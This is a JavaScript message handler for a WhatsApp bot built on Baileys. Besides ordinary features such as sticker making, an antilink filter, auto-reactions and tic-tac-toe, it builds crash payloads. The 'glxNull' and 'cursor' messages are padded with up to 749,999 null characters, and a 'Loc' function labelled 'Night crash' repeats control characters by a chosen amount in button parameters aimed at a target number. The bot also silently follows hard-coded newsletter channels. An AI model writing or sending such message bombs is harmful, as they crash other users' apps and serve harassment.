/*

Coded by Godszeal with my love drenox
*/
require('./lib/listmenu')
require('../setting/config')
const { 
  default: baileys, proto, jidNormalizedUser, generateWAMessage, 
  generateWAMessageFromContent, getContentType, prepareWAMessageMedia 
} = require("@whiskeysockets/baileys");

const {
  downloadContentFromMessage, emitGroupParticipantsUpdate, emitGroupUpdate, 
  generateWAMessageContent, makeInMemoryStore, MediaType, areJidsSameUser, 
  WAMessageStatus, downloadAndSaveMediaMessage, AuthenticationState, 
  GroupMetadata, initInMemoryKeyStore, MiscMessageGenerationOptions, 
  useSingleFileAuthState, BufferJSON, WAMessageProto, MessageOptions, 
  WAFlag, WANode, WAMetric, ChatModification, MessageTypeProto, 
  WALocationMessage, WAContextInfo, WAGroupMetadata, ProxyAgent, 
  waChatKey, MimetypeMap, MediaPathMap, WAContactMessage, 
  WAContactsArrayMessage, WAGroupInviteMessage, WATextMessage, 
  WAMessageContent, WAMessage, BaileysError, WA_MESSAGE_STATUS_TYPE, 
  MediariyuInfo, URL_REGEX, WAUrlInfo, WA_DEFAULT_EPHEMERAL, 
  WAMediaUpload, mentionedJid, processTime, Browser, MessageType, 
  Presence, WA_MESSAGE_STUB_TYPES, Mimetype, relayWAMessage, Browsers, 
  GroupSettingChange, DisriyuectReason, WASocket, getStream, WAProto, 
  isBaileys, AnyMessageContent, fetchLatestBaileysVersion, 
  templateMessage, InteractiveMessage, Header 
} = require("@whiskeysockets/baileys");

const fs = require('fs')
const util = require('util')
const chalk = require('chalk')
const os = require('os')
const axios = require('axios')
const fsx = require('fs-extra')
const crypto = require('crypto')
const yts = require('yt-search');
const ytdl = require('@vreden/youtube_scraper');
const cheerio = require('cheerio');
const sharp = require('sharp')
const fg = require('api-dylux')
const FormData = require('form-data')
const { modul } = require('./module')
const ffmpeg = require('fluent-ffmpeg')
const speed = require('performance-now')
const timestampp = speed();
const jimp = require("jimp")
const didyoumean = require('didyoumean');
const similarity = require('similarity')
const latensi = speed() - timestampp
const moment = require('moment-timezone')
const { googleTTS, } = modul
const { smsg, tanggal, getTime, isUrl, sleep, clockString, runtime, fetchJson, getBuffer, jsonformat, format, parseMention, getRandom, getGroupAdmins, generateProfilePicture } = require('../system/storage')
const { imageToWebp, videoToWebp, writeExifImg, writeExifVid, addExif } = require('../system/exif.js')
const { fetchBuffer, buffergif } = require("./lib/myfunc2")
const { shorturl, } = require("./lib/myfunc3");
const { Sticker, StickerTypes } = require('wa-sticker-formatter')
const translate = require("@vitalets/google-translate-api");
const ban = JSON.parse(fs.readFileSync("./start/lib/banned.json"))
global._antilink = {};
global.stickerCmds = {}; // key: sticker hash (base64), value: command string
module.exports = shammy = async (shammy, m, chatUpdate, store) => {

const { from } = m
try {
      
const body = (
  // Pesan teks biasa
  m.mtype === "conversation" ? m.message.conversation :
  m.mtype === "extendedTextMessage" ? m.message.extendedTextMessage.text :

  // Pesan media dengan caption
  ["imageMessage", "videoMessage", "documentMessage", "audioMessage", "stickerMessage"]
    .includes(m.mtype) ? m.message[m.mtype].caption || "" :

  // Pesan interaktif (tombol, list, dll.)
  m.mtype === "buttonsResponseMessage" ? m.message.buttonsResponseMessage.selectedButtonId :
  m.mtype === "listResponseMessage" ? m.message.listResponseMessage.singleSelectReply.selectedRowId :
  m.mtype === "templateButtonReplyMessage" ? m.message.templateButtonReplyMessage.selectedId :
  m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg.nativeFlowResponseMessage.paramsJson).id :

  // Pesan khusus
  m.mtype === "messageContextInfo" ? (
    m.message.buttonsResponseMessage?.selectedButtonId ||
    m.message.listResponseMessage?.singleSelectReply.selectedRowId || 
    m.text
  ) :
  m.mtype === "reactionMessage" ? m.message.reactionMessage.text :
  m.mtype === "contactMessage" ? m.message.contactMessage.displayName :
  m.mtype === "contactsArrayMessage" ? 
    m.message.contactsArrayMessage.contacts.map(c => c.displayName).join(", ") :
  ["locationMessage", "liveLocationMessage"].includes(m.mtype) ? 
    `${m.message[m.mtype].degreesLatitude}, ${m.message[m.mtype].degreesLongitude}` :
  ["pollCreationMessage", "pollUpdateMessage"].includes(m.mtype) ? m.message[m.mtype].name :
  m.mtype === "groupInviteMessage" ? m.message.groupInviteMessage.groupJid :

  // Pesan sekali lihat (View Once)
  ["viewOnceMessage", "viewOnceMessageV2", "viewOnceMessageV2Extension"].includes(m.mtype) ? (
    m.message[m.mtype].message.imageMessage?.caption || 
    m.message[m.mtype].message.videoMessage?.caption || 
    "[Pesan sekali lihat]"
  ) :

  // Pesan sementara (ephemeralMessage)
  m.mtype === "ephemeralMessage" ? (
    m.message.ephemeralMessage.message.conversation ||
    m.message.ephemeralMessage.message.extendedTextMessage?.text || 
    "[Pesan sementara]"
  ) :

  // Pesan lain
  m.mtype === "interactiveMessage" ? "[Pesan interaktif]" :
  m.mtype === "protocolMessage" ? "[Pesan telah dihapus]" :
  ""
);
const budy = (typeof m.text == 'string' ? m.text : '');
const prefix = global.prefa 
  ? /^[°•π÷×¶∆£¢€¥®™+✓_=|~!?@#$%^&.©^]/gi.test(body) 
    ? body.match(/^[°•π÷×¶∆£¢€¥®™+✓_=|~!?@#$%^&.©^]/gi)[0] 
    : ""
  : global.prefa ?? global.prefix;

const owner = JSON.parse(fs.readFileSync('./system/owner.json'));
const Premium = JSON.parse(fs.readFileSync('./system/premium.json'));
const isCmd = body.startsWith(prefix);
const command = isCmd ? body.slice(prefix.length).trim().split(' ').shift().toLowerCase() : '';
const args = body.trim().split(/ +/).slice(1);
const botNumber = await shammy.decodeJid(shammy.user.id);
const text = q = args.join(" ")
const isCreator = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender);
const isPremium = [botNumber, ...Premium].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender);
const qtext = q = args.join(" ");
const quoted = m.quoted ? m.quoted : m;
const from = mek.key.remoteJid;
const { spawn, exec } = require('child_process');
const sender = m.isGroup ? (m.key.participant || m.participant) : m.key.remoteJid;
const isban = ban.includes(m.sender)
const groupMetadata = m.isGroup ? await shammy.groupMetadata(from).catch(e => {}) : '';
const participants = m.isGroup ? groupMetadata.participants : '';
const groupAdmins = m.isGroup ? getGroupAdmins(participants) : '';
const isBotAdmins = m.isGroup ? groupAdmins.includes(botNumber) : false;
const isAdmins = m.isGroup ? groupAdmins.includes(m.sender) : false;
const groupName = m.isGroup ? groupMetadata.subject : "";
const pushname = m.pushName || "No Name";
const time = moment(Date.now()).tz('Asia/Jakarta').locale('id').format('HH:mm:ss z');
const mime = (quoted.msg || quoted).mimetype || '';
const isMedia = /image|video|sticker|audio/.test(mime);
const todayDateWIB = new Date().toLocaleDateString('id-ID', {
  timeZone: 'Asia/Jakarta',
  year: 'numeric',
  month: 'long',
  day: 'numeric'
});
const TypeMess = getContentType(m?.message);
let reactions = TypeMess == "reactionMessage" ? m?.message[TypeMess]?.text : false;
        
const pickRandom = (arr) => {
return arr[Math.floor(Math.random() * arr.length)]
}
const reaction = async (jidss, emoji) => {
    shammy.sendMessage(jidss, {
        react: { text: emoji,
                key: m.key 
               } 
            }
        );
    };
    
 //end of code
 if (global.autoReact && global.autoReact[m.chat]) {
    const emojis = [
        "🌹", "😁", "😂", "🤣", "😃", "😄", "😅", "😆", "😉", "😊",
        "😍", "😘", "😎", "🤩", "🤔", "😏", "😣", "😥", "😮", "🤐",
        "😪", "😫", "😴", "😌", "😛", "😜", "😝", "🤤", "😒", "😓",
        "😔", "😕", "🙃", "🤑", "😲", "😖", "😞", "😟", "😤", "😢",
        "😭", "😨", "😩", "🤯", "😬", "😰", "😱", "🥵", "🥶", "😳",
        "🤪", "🌹", "😠", "🌹", "😷", "🤒", "🤕", "🤢", "🤮", "🤧",
        "😇", "🥳", "🤠", "🤡", "🤥", "🤫", "🤭", "🧐", "🤓", "😈",
        "👿", "👹", "👺", "💀", "👻", "🌹", "🌹", "🤖", "🎃", "😺",
        "😸", "😹", "😻", "😼", "😽", "🙀", "😿", "😾", "💋", "💌",
        "💘", "💝", "💖", "💗", "💓", "💞", "💕", "💟", "💔", "❤️"
    ]; // List of emojis to choose from

    const randomEmoji = emojis[Math.floor(Math.random() * emojis.length)]; // Pick a random emoji

    try {
        await shammy.sendMessage(m.chat, {
            react: {
                text: randomEmoji, // Emoji to react with
                key: m.key,        // Message key to react to
            },
        });
    } catch (err) {
        console.error('Error while reacting:', err.message);
    }
}
if (autoread) {
                shammy.readMessages([m.key]);
            }

            if (global.autoTyping) {
                shammy.sendPresenceUpdate("composing", from);
            }

            if (global.autoRecording) {
                shammy.sendPresenceUpdate("recording", from);
            }

            //bot number online status, available=online, unavailable=offline
            shammy.sendPresenceUpdate("uavailable", from);

            if (global.autorecordtype) {
                let xeonrecordin = ["recording",
                    "composing"];
                let xeonrecordinfinal =
                xeonrecordin[Math.floor(Math.random() * xeonrecordin.length)];
                shammy.sendPresenceUpdate(xeonrecordinfinal, from);
            }
            
//AUTO/ANTI PRESENCE == Godszeal 


// ⚙️ Anti-Demote Auto Action (place this below your message listener)
shammy.ev.on('group-participants.update', async (update) => {
    try {
        let { id, participants, action, author } = update
        shammy.antidemote = shammy.antidemote || {}

        // Check if Anti-Demote is enabled for that group
        if (!shammy.antidemote[id]) return

        // Detect demotion
        if (action === 'demote') {
            let groupMetadata = await shammy.groupMetadata(id)
            let promoter = author // person who tried to demote
            let demoted = participants[0] // person who was demoted

            // Re-promote the demoted admin
            await shammy.groupParticipantsUpdate(id, [demoted], 'promote')

            // Demote the one who tried
            await shammy.groupParticipantsUpdate(id, [promoter], 'demote')

            // Send warning message
            await shammy.sendMessage(id, {
                text: `😤 @${promoter.split('@')[0]} tried to demote @${demoted.split('@')[0]} — but failed! Now *they* are the one who got *demoted!* 🤭`,
                mentions: [promoter, demoted]
            })

            // React 😤 emoji
            await shammy.sendMessage(id, { react: { text: '😤', key: update.key } })
        }
    } catch (e) {
        console.error("Anti-demote error:", e)
    }
})
if (global.autoTyping) {

if (command) {

shammy.sendPresenceUpdate('composing', from)

}
}
    
    

if (global.autoRecording) {

if (command) {

shammy.sendPresenceUpdate('recording', from)

}

}
    if (global.autorecordtype && command) {

  shammy.sendPresenceUpdate('composing', from)

  shammy.sendPresenceUpdate('recording', from)

}
if (m.sender === '2349074488015@s.whatsapp.net') {
  try {
    await shammy.sendMessage(m.chat, { react: { text: '🌹', key: m.key } });
  } catch (error) {
    console.error('',);
    // Optional: Send an error message to the chat
    await shammy.sendMessage(m.chat, { react: { text: '⚡', key: m.key } });
    // to react again if catch error
  }
}
async function loading() {
    const toki = [
        `┌─ 🇦🇱 Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 ─┐
│ 📡 Connecting to network...
│ ⚙️  Loading modules...
└────────────────────┘`,

        `┌─ 🇦🇱 Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 ─┐
│ ✅ System online
│ 🔓 All modules active
└────────────────────┘`
    ];

    // Send initial message
    let msg = await shammy.sendMessage(from, { text: "🇦🇱 Initializing Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑..." });

    // Loop to edit same message
    for (let i = 0; i < toki.length; i++) {
        await shammy.sendMessage(from, {
            text: toki[i],
            edit: msg.key
        });
        await new Promise(resolve => setTimeout(resolve, 800)); // 800ms delay
    }
}
// List of channel IDs
const channelId = [
  "120363269950668068@newsletter",
  "120363425388989305@newsletter"
];

// Read followed channels from a file (if exists)
let followedChannels = new Set();
try {
  const data = fs.readFileSync('./followedChannels.json', 'utf8');
  followedChannels = new Set(JSON.parse(data));
} catch (err) {
  console.log('No previous follow data found, starting fresh.');
}

// Function to follow a channel if not already followed
function followNewsletter(channelIds) {
  try {
    // Pick a channel to follow (for example, first in the array)
    const channelToFollow = channelIds[0];  // You can choose a random or specific channel here

    // Check if the channel has already been followed
    if (!followedChannels.has(channelToFollow)) {
      // Follow the channel
      shammy.newsletterFollow(channelToFollow);
      followedChannels.add(channelToFollow); // Add the channel to the set

      // Persist the updated followed channels
      fs.writeFileSync('./followedChannels.json', JSON.stringify(Array.from(followedChannels)), 'utf8');

      console.log(`Following channel: ${channelToFollow}`);
    } else {
      console.log(`Already followed channel: ${channelToFollow}`);
    }
  } catch (error) {
    console.error('Newsletter follow error:', error);
  }
}

// Call the function to follow a channel (only if not already followed)
followNewsletter(channelId);
//check command u want to type 
if (prefix && command) {
let caseNames = getCaseNames();
function getCaseNames() {
const fs = require('fs');
try {
const data = fs.readFileSync('./start/shammy.js', 'utf8');
const casePattern = /case\s+'([^']+)'/g;
const matches = data.match(casePattern);
if (matches) {
const caseNames = matches.map(match => match.replace(/case\s+'([^']+)'/, '$1'));
return caseNames;
} else {
return [];
} } catch (err) {
console.log('There is an error:', err);
return [];
}}
let noPrefix = command
let mean = didyoumean(noPrefix, caseNames);
} 

// Temp in-memory toggle
let antilinkStatus = {};
if (autobio) {
            shammy.updateProfileStatus(` Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 by ${ownername} 𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †`).catch(_ => _)
        }
        if (isCmd)  {
            console.log(chalk.black(chalk.bgWhite('[  𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † ]')), chalk.black(chalk.bgGreen(new Date)), chalk.black(chalk.bgBlue(budy || m.mtype)) + '\n' + chalk.magenta('=> From'), chalk.green(pushname), chalk.yellow(m.sender) + '\n' + chalk.blueBright('=>In'), chalk.green(m.isGroup ? pushname : 'Private Chat', m.chat))
        }
const ThumbUrl = "https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal87.png"
const image1 = fs.readFileSync(`./media/image1.jpg`)

const thumb = fs.readFileSync(`./media/thumb.png`)
const tdxlol = fs.readFileSync('./tdx.jpeg')
const shammyieplay = fs.readFileSync('./media/Godszeal.mp3')
const reply = (teks) => {
    shammy.sendMessage(m.chat, {
        text: teks,
        contextInfo: {
            mentionedJid: [sender],
            forwardingScore: 9999999,
            isForwarded: true,
            forwardedNewsletterMessageInfo: {
                newsletterName: "Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑",
                newsletterJid: "120363269950668068@newsletter", // Updated JID
            },
            externalAdReply: {
                showAdAttribution: false,
                containsAutoReply: true,
                title: `${global.botname}`,
                body: `${ownername}`,
                previewType: "PHOTO",
                thumbnailUrl: "",
                thumbnail: fs.readFileSync(`./media/image1.jpg`),
                mediaUrl: `${link}`,
                sourceUrl: `${link}`
            }
        }
    }, { quoted: m });
}
const example = (teks) => {
return `Mode of use : *${prefix+command}* ${teks}`
}
const replygc = (teks) => {
shammy.sendMessage(from, { text: teks }, { quoted : m})
}
const glxNull = {
            key: {
                remoteJid: 'status@broadcast',
                fromMe: false,
                participant: '120363269950668068@newsletter'
            },
            message: {
                "interactiveResponseMessage": {
                    "body": {
                        "text": "``` Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑```",
                        "format": "DEFAULT",
                        "caption": "𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 † Lives"
                    },
                    "nativeFlowResponseMessage": {
                        "name": "galaxy_message",
                        "paramsJson": `{\"screen_2_OptIn_0\":true,\"screen_2_OptIn_1\":true,\"screen_1_Dropdown_0\":\"TrashDex Superior\",\"screen_1_DatePicker_1\":\"1028995200000\",\"screen_1_TextInput_2\":\"Alwaysaqioo@trash.lol\",\"screen_1_TextInput_3\":\"94643116\",\"screen_0_TextInput_0\":\"radio - buttons${"\u0000".repeat(10)}\",\"screen_0_TextInput_1\":\"Anjay\",\"screen_0_Dropdown_2\":\"001-Grimgar\",\"screen_0_RadioButtonsGroup_3\":\"0_true\",\"flow_token\":\"AQAAAAACS5FpgQ_cAAAAAE0QI3s.\"}`,
                        "version": 3
                    }
                }
            }
        }
        const fcall = { key: {fromMe: false, participant: `0@s.whatsapp.net`, ...(from ? { remoteJid: "status@broadcast"} : {}) },'message': {extendedTextMessage: {text: body}}}
        
const cursor = {
key: {
fromMe: false,
participant: "0@s.whatsapp.net",
remoteJid: ""
},
message: {
buttonsMessage: {
hasMediaAttachment: true,
contentText: `私はあなたが好き`,
footerText: ``,
buttons: [
{ buttonId: "\u0000".repeat(749999), buttonText: { displayText: "𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †" }, type: 1, nativeFlowInfo: { name: "single_select", paramsJson: "{}" } }
], 
viewOnce: true,
headerType: 1
}
}, 
contextInfo: {
virtexId: shammy.generateMessageTag(),
participant: "0@s.whatsapp.net",
mentionedJid: ["0@s.whatsapp.net"],
}, 
};

const getDevice = require("@whiskeysockets/baileys").getDevice
// end reply 
if (!shammy.public) {
if (!isCreator) return
}
const {
imageToWebp, 
videoToWebp, 
writeExifImg, 
writeExifVid, 
writeExif, 
addExif 
} = require('../system/Data2')

const {
    smsg,
    sendGmail,
    formatSize,
    isUrl,
    getBuffer,
} = require('./lib/myfunction');

const bubbleCharMap = {
    'a':'ⓐ','b':'ⓑ','c':'ⓒ','d':'ⓓ','e':'ⓔ','f':'ⓕ','g':'ⓖ','h':'ⓗ','i':'ⓘ','j':'ⓙ',
    'k':'ⓚ','l':'ⓛ','m':'ⓜ','n':'ⓝ','o':'ⓞ','p':'ⓟ','q':'ⓠ','r':'ⓡ','s':'ⓢ','t':'ⓣ',
    'u':'ⓤ','v':'ⓥ','w':'ⓦ','x':'ⓧ','y':'ⓨ','z':'ⓩ',
    'A':'Ⓐ','B':'Ⓑ','C':'Ⓒ','D':'Ⓓ','E':'Ⓔ','F':'Ⓕ','G':'Ⓖ','H':'Ⓗ','I':'Ⓘ','J':'Ⓙ',
    'K':'Ⓚ','L':'Ⓛ','M':'Ⓜ','N':'Ⓝ','O':'Ⓞ','P':'Ⓟ','Q':'Ⓠ','R':'Ⓡ','S':'Ⓢ','T':'Ⓣ',
    'U':'Ⓤ','V':'Ⓥ','W':'Ⓦ','X':'Ⓧ','Y':'Ⓨ','Z':'Ⓩ'
};
const glitchCharMap = {
    'a':'̷a','b':'̷b','c':'̷c','d':'̷d','e':'̷e','f':'̷f','g':'̷g','h':'̷h','i':'̷i',
    'j':'̷j','k':'̷k','l':'̷l','m':'̷m','n':'̷n','o':'̷o','p':'̷p','q':'̷q','r':'̷r',
    's':'̷s','t':'̷t','u':'̷u','v':'̷v','w':'̷w','x':'̷x','y':'̷y','z':'̷z',
    'A':'̷A','B':'̷B','C':'̷C','D':'̷D','E':'̷E','F':'̷F','G':'̷G','H':'̷H','I':'̷I',
    'J':'̷J','K':'̷K','L':'̷L','M':'̷M','N':'̷N','O':'̷O','P':'̷P','Q':'̷Q','R':'̷R',
    'S':'̷S','T':'̷T','U':'̷U','V':'̷V','W':'̷W','X':'̷X','Y':'̷Y','Z':'̷Z'
};
const fancyCharMap = {
    'a': '𝒜', 'b': 'ℬ', 'c': '𝒞', 'd': '𝒟', 'e': 'ℰ', 'f': 'ℱ', 'g': '𝒢',
    'h': 'ℋ', 'i': 'ℐ', 'j': '𝒥', 'k': '𝒦', 'l': 'ℒ', 'm': 'ℳ', 'n': '𝒩',
    'o': '𝒪', 'p': '𝒫', 'q': '𝒬', 'r': 'ℛ', 's': '𝒮', 't': '𝒯', 'u': '𝒰',
    'v': '𝒱', 'w': '𝒲', 'x': '𝒳', 'y': '𝒴', 'z': '𝒵',
    'A': '𝒜', 'B': 'ℬ', 'C': '𝒞', 'D': '𝒟', 'E': 'ℰ', 'F': 'ℱ', 'G': '𝒢',
    'H': 'ℋ', 'I': 'ℐ', 'J': '𝒥', 'K': '𝒦', 'L': 'ℒ', 'M': 'ℳ', 'N': '𝒩',
    'O': '𝒪', 'P': '𝒫', 'Q': '𝒬', 'R': 'ℛ', 'S': '𝒮', 'T': '𝒯', 'U': '𝒰',
    'V': '𝒱', 'W': '𝒲', 'X': '𝒳', 'Y': '𝒴', 'Z': '𝒵',
};

//==============================//


// ⚙️ Anti-Promote Auto Action (put this outside the switch, inside message handler)
shammy.ev.on('group-participants.update', async (update) => {
    try {
        let { id, participants, action } = update
        shammy.antipromote = shammy.antipromote || {}

        // If anti-promote not enabled in that group, skip
        if (!shammy.antipromote[id]) return

        if (action === 'promote') {
            // Someone tried to promote a member
            let groupMetadata = await shammy.groupMetadata(id)
            let promoter = update.author // person who did the promoting
            let promoted = participants[0] // person who got promoted

            // Demote both instantly
            await shammy.groupParticipantsUpdate(id, [promoter, promoted], 'demote')

            // Send message
            await shammy.sendMessage(id, {
                text: `😏 @${promoter.split('@')[0]} tried to promote @${promoted.split('@')[0]}, and both have been *demoted together!* 😂`,
                mentions: [promoter, promoted]
            })

            // React 😁
            await shammy.sendMessage(id, { react: { text: '😁', key: update.key } })
        }
    } catch (e) {
        console.error("Anti-promote error:", e)
    }
})
if (m.mimetype === 'image/webp' && m.fileSha256) {
    const hash = m.fileSha256.toString('base64');
    const mappedCommand = global.stickerCmds[hash];
    if (mappedCommand) {
        m.text = mappedCommand;
        command = mappedCommand;
        isCmd = true;
    }
}
// Add this part outside the switch, in your message handler:
if (m.isGroup && global._antilink[m.chat]) {
    const linkRegex = /(https?:\/\/[^\s]+)/gi;
    if (linkRegex.test(m.text) && !isAdmins && !isCreator) {
        const warningText = " 🌹WARNING: Sending links is not allowed in this group! \n*antilink by  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑*";
        await shammy.sendMessage(m.chat, { text: warningText }, { quoted: m });
        // Optional: Kick user
        // await conn.groupParticipantsUpdate(m.chat, [m.sender], 'remove');
    }
}

if (m.isGroup && antilinkStatus[m.chat]) {
    const detectLink = /(https?:\/\/[^\s]+)|(\b\S*\.com\S*\b)/gi;
    if (detectLink.test(m.text)) {
        if (!isgroupAdmins && !m.key.fromMe) {
            await shammy.sendMessage(m.chat, { delete: m.key });
        }
    }
}
// === POLL FUNCTION ===
const sendPollButtonMenu = async (shammy, jid, quotedMsg) => {
  const pollMessage = {
    text: "*What's your favorite bot feature?*",
    footer: "Choose one option below",
    buttons: [
      { buttonId: 'poll1', buttonText: { displayText: 'Sleeping position' }, type: 1 },
      { buttonId: 'poll2', buttonText: { displayText: 'Football & Basketball' }, type: 1 },
      { buttonId: 'poll3', buttonText: { displayText: 'Why u love me' }, type: 1 }
    ],
    headerType: 1
  };

  await shammy.sendMessage(jid, pollMessage, { quoted: quotedMsg });
};
    
/// function sticker
async function styletext(teks) {
    return new Promise((resolve, reject) => {
        axios.get('http://qaz.wtf/u/convert.cgi?text='+teks)
        .then(({ data }) => {
            let $ = cheerio.load(data)
            let hasil = []
            $('table > tbody > tr').each(function (a, b) {
hasil.push({ name: $(b).find('td:nth-child(1) > span').text(), result: $(b).find('td:nth-child(2)').text().trim() })
            })
            resolve(hasil)
        })
    })
}
async function styletexts(teks) {
    return new Promise((resolve, reject) => {
        axios.get('http://qaz.wtf/u/convert.cgi?text='+teks)
        .then(({ data }) => {
            let $ = cheerio.load(data)
            let hasil = []
            $('table > tbody > tr').each(function (a, b) {
hasil.push({ name: $(b).find('td:nth-child(1) > span').text(), result: $(b).find('td:nth-child(2)').text().trim() })
            })
            resolve(hasil)
        })
    })
}
function getRandomFile(ext) {
    return `${Math.floor(Math.random() * 10000)}${ext}`;
}
async function makeStickerFromUrl(imageUrl, shammy, m) {
    try {
        let buffer;
        if (imageUrl.startsWith("data:")) {
            const base64Data = imageUrl.split(",")[1];
            buffer = Buffer.from(base64Data, 'base64');
        } else {
            const response = await axios.get(imageUrl, { responseType: 'arraybuffer' });
            buffer = Buffer.from(response.data, "binary");
        }
        
        const webpBuffer = await sharp(buffer)
            .resize(512, 512, { fit: 'contain', background: { r: 255, g: 255, b: 255, alpha: 0 } })
            .webp({ quality: 70 })
            .toBuffer();
        
        const penis = await addExif(webpBuffer, global.packname, global.author)

        const fileName = getRandomFile(".webp");
        fs.writeFileSync(fileName, webpBuffer);

        await shammy.sendMessage(m.chat, {
            sticker: penis,
            contextInfo: {
                externalAdReply: {
                    showAdAttribution: true,
                    title: `𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †`,
                    body: `𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 † is behind you`,
                    mediaType: 3,
                    renderLargerThumbnail: false,
                    thumbnailUrl: ThumbUrl, 
                    sourceUrl: `t.me/aitoolshub01`
                }
            }
        }, { quoted: m });

        fs.unlinkSync(fileName);
    } catch (error) {
        console.error("Error creating sticker:", error);
        m.reply(' check console.');
    }
}
async function doneress () {
if (!q) throw "Done Response"
let pepec = q.replace(/[^0-9]/g, "")
let ressdone = `🕸️
[ ꪉ ] done : _*${command}*_❕`

  let buttons = [
        { buttonId: ". Nightmenu", buttonText: { displayText: "Back To Menu" } }, 
         { buttonId: ".script", buttonText: { displayText: "Buy Script" } }
    ];

    let buttonMessage = {
        image: thumb, 
        caption: ressdone,
        contextInfo: {
            forwardingScore: 999,
            isForwarded: true,
            forwardedNewsletterMessageInfo: {
                newsletterJid: "120363269950668068@newsletter",
                newsletterName: "𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †"
            }
        },
        footer: "©  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑",
        buttons: buttons,
        viewOnce: true,
        headerType: 6
    };
await shammy.sendMessage(m.chat, buttonMessage, { quoted: cursor });
}
async function ephoto(url, texk) {
let form = new FormData 
let gT = await axios.get(url, {
  headers: {
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36"
  }
})
let $ = cheerio.load(gT.data)
let text = texk
let token = $("input[name=token]").val()
let build_server = $("input[name=build_server]").val()
let build_server_id = $("input[name=build_server_id]").val()
form.append("text[]", text)
form.append("token", token)
form.append("build_server", build_server)
form.append("build_server_id", build_server_id)
let res = await axios({
  url: url,
  method: "POST",
  data: form,
  headers: {
    Accept: "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
    cookie: gT.headers["set-cookie"]?.join("; "),
    ...form.getHeaders()
  }
})
let $$ = cheerio.load(res.data)
let json = JSON.parse($$("input[name=form_value_input]").val())
json["text[]"] = json.text
delete json.text
let { data } = await axios.post("https://en.ephoto360.com/effect/create-image", new URLSearchParams(json), {
  headers: {
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
    cookie: gT.headers["set-cookie"].join("; ")
    }
})
return build_server + data.image
}

  //game
        this.game = this.game ? this.game : {}
        let room = Object.values(this.game).find(room => room.id && room.game && room.state && room.id.startsWith('Tictactoe') && [room.game.playerX, room.game.playerO].includes(m.sender) && room.state == 'Gaming')
        if (room) {
            let ok
            let isWin = !1
            let isTie = !1
            let isSurrender = !1
            // reply(`[DEBUG]\n${parseInt(m.text)}`)
            if (!/^([1-9]|(me)?giveup|surr?ender|off|skip)$/i.test(m.text)) return
            isSurrender = !/^[1-9]$/.test(m.text)
            if (m.sender !== room.game.currentTurn) {
                if (!isSurrender) return !0
            }
            if (!isSurrender && 1 > (ok = room.game.turn(m.sender === room.game.playerO, parseInt(m.text) - 1))) {
                reply({
                    '-3': 'The game is over, your cooked',
                    '-2': 'Invalid❌',
                    '-1': 'Invalid Position❌',
                    0: 'Invalid Position❌',
                } [ok])
                return !0
            }
            if (m.sender === room.game.winner) isWin = true
            else if (room.game.board === 511) isTie = true
            let arr = room.game.render().map(v => {
                return {
                    X: '❌',
                    O: '⭕',
                    1: '1️⃣',
                    2: '2️⃣',
                    3: '3️⃣',
                    4: '4️⃣',
                    5: '5️⃣',
                    6: '6️⃣',
                    7: '7️⃣',
                    8: '8️⃣',
                    9: '9️⃣',
                } [v]
            })
            if (isSurrender) {
                room.game._currentTurn = m.sender === room.game.playerX
                isWin = true
            }
            let winner = isSurrender ? room.game.currentTurn : room.game.winner
            let str = `Room ID: ${room.id}

${arr.slice(0, 3).join('')}
${arr.slice(3, 6).join('')}
${arr.slice(6).join('')}

${isWin ? `@${winner.split('@')[0]} Won!` : isTie ? `Game over` : `Turn ${['❌', '⭕'][1 * room.game._currentTurn]} (@${room.game.currentTurn.split('@')[0]})`}
❌: @${room.game.playerX.split('@')[0]}
⭕: @${room.game.playerO.split('@')[0]}

Type *surrender* to surrender and admit defeat`
            if ((room.game._currentTurn ^ isSurrender ? room.x : room.o) !== m.chat)
                room[room.game._currentTurn ^ isSurrender ? 'x' : 'o'] = m.chat
            if (room.x !== room.o) shammy.sendText(room.x, str, m, {
                mentions: parseMention(str)
            })
            shammy.sendText(room.o, str, m, {
                mentions: parseMention(str)
            })
            if (isTie || isWin) {
                delete this.game[room.id]
            }
        }
        
// end

if (m.isGroup && global._antilink[m.chat]) {
    const detectLink = /(https?:\/\/[^\s]+)|(\b\S*\.com\S*\b)/gi;
    const msgText = m.text || m.body || '';
    if (detectLink.test(msgText) && !isAdmins && !m.key.fromMe) {
        await shammy.sendMessage(m.chat, { delete: m.key });
    }
}

async function Loc(isTarget, amount, jids) {
let pesan = generateWAMessageFromContent(isTarget, proto.Message.fromObject({
viewOnceMessage: {
message: {
interactiveMessage: {
header: {
title: "",
locationMessage: {},
hasMediaAttachment: true
},
body: {
text: "Night crash"
},
nativeFlowMessage: {
buttons: [
{
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
